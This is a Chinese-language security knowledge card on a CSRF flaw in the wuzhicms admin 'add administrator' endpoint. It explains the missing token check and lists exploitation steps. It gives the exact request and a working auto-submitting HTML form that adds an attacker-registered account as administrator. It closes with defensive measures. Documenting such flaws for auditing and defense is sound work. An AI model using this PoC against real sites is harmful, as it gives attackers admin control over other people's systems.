---
id: web-generic-csrf-wuzhicms-admin-power-add-frontend-account
title: wuzhicms 后台「添加管理员」无 CSRF Token：诱导已登录管理员提交表单，把攻击者自注册的前台账号提为管理员
type: scenario
domain: web
path: web/generic/csrf
technique: wuzhicms-power-add-no-token-frontend-account-promotion
aliases:
- wuzhicms CSRF
- wuzhicms 添加管理员 CSRF
- power add 无 token
- 前台账号绑定管理员
- 后台 CSRF 提权
tags:
- php
- wuzhicms
- csrf
- cms
- admin
- source-audit
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V786
  verified_at: '2026-11-14T22:41:56+08:00'
  notes: 已对照原文61图核对add()代码与Burp请求；确认无Token/Referer校验；修正PoC说明：原文Burp PoC缺form[role]导致implode() warning，本卡补form[role][]；CSRF成功后的后台登录未在原文验证，最终效果按代码推断
---

## 一句话结论

wuzhicms 后台「系统设置 → 权限管理 → 添加管理员」（`coreframe/app/core/admin/power.php` 的 `add()`）只校验 `submit`、`username` 等业务字段，没有 CSRF Token 也没有来源校验；又因前台注册完全开放，攻击者可先注册自己的前台账号，再构造自动提交的跨站表单，诱使已登录的管理员触发，从而把该前台账号写入 `admin` 表并指定角色——攻击者随后用自己掌握的密码登录后台。

## 原理

- **add() 的处理逻辑**：`isset($GLOBALS['submit'])` 后取 `form[username]`，从 `member` 表查出该前台账号的 `uid`，检查是否已在 `admin` 表；未存在则组织 `formdata`（`uid`、按需生成的 `password`/`factor`、`role`、`truename`）并 `insert('admin', $formdata)`。全程无 CSRF token、无 Referer 校验、无二次确认。
- **前台注册开放**：`index.php?m=member&v=register` 可任意注册（原文实测注册 `test` 成功；注册页带图形验证码，人工通过即可），所以攻击者不需要受害者提供任何账号，自己造一个待提权的 `uid` 即可。
- **为什么能提权**：表单字段 `role[]` 直接来自请求，add() 用 `implode(',', $GLOBALS['form']['role'])` 写入；密码字段若为空则用数据库空密码、若设置则由攻击者指定，攻击者完全掌握最终凭据。
- **浏览器会话**：管理员登录后台后 Cookie 在有效期内，任意站点页面自动 POST 到目标域都会携带会话；后端仅凭会话识别管理员，因此跨站表单等价于管理员本人操作。

## 触发条件

- 管理员已登录 wuzhicms 后台，并访问了攻击者控制的页面（或存在 XSS/恶意广告位等投放点）。
- 前台注册功能开放（默认开放）。
- 目标站点未对后台 POST 做 Token/Referer/SameSite 等 CSRF 防护（本文代码即如此）。

## 利用步骤

1. 攻击者在目标站注册前台账号（如 `test/test`），记录用户名与密码。
2. 抓取管理员「添加管理员」请求：`POST /index.php?m=core&f=power&v=add&_su=wuzhicms&_menuid=61&_submenuid=62`，数据体 `form[username]=test&form[password]=test&form[truename]=111&submit=提交`。
3. 用 Burp「CSRF PoC generator」等工具生成自动提交 HTML，放到攻击者站点/钓鱼页。
4. 诱导管理员访问该页面：表单以管理员会话提交，`test` 被加入 `admin` 表。
5. 攻击者用 `test` 登录后台（`index.php?m=core&f=index&v=login&_su=wuzhicms`），确认权限（`role` 可指定为高权限角色组）。

## PoC

```html
<html><body>
<form action="http://target/index.php?m=core&f=power&v=add&_su=wuzhicms&_menuid=61&_submenuid=62" method="POST">
  <input type="hidden" name="form[username]" value="test">
  <input type="hidden" name="form[password]" value="test">
  <input type="hidden" name="form[truename]" value="111">
  <input type="hidden" name="form[role][]" value="1">
  <input type="hidden" name="submit" value="提交">
</form>
<script>document.forms[0].submit();</script>
</body></html>
```

说明：原文 Burp CSRF PoC 只含 `form[username]`/`form[password]`/`form[truename]`/`submit` 四个字段，缺 `form[role]` 会触发 `implode()` warning；本卡补上 `form[role][]` 使插入管理员成功。原文未展示 CSRF 成功后登录后台的完整截图，最终效果按 add() 代码逻辑推断。

## 变体与关联

- 变体：若后台存在其他无 Token 的增删改入口（原文同框架的多处管理功能），同一诱导方式可批量执行。
- 关联：[[web-generic-csrf-missing-token-state-changing-endpoint]]（无 Token 状态变更的通法）；[[web-generic-csrf-samesite-lax-120s-cookie-refresh-post-window]]、[[web-generic-csrf-json-text-plain-form-enctype]]（Cookie SameSite 与表单编码维度的绕过）。
- 边界：依赖管理员会话与前台注册开放；原文请求未带 `form[role]`，响应出现 `implode()` warning（`role` 字段为空导致），补 `form[role][]` 即可正常插入；CSRF 成功后的后台登录未在原文验证。

## 检测与防御

- 后台所有 POST 强制 CSRF Token 并与会话绑定；校验 `Origin/Referer`；后台会话 Cookie 设 `SameSite=Strict` 或 `Lax`。
- 添加管理员等敏感操作要求管理员重新输入密码（二次认证），并记录审计日志。
- 前台注册加验证码/审核，降低攻击者批量准备账号的能力；及时修补/替换停止维护的 wuzhicms。
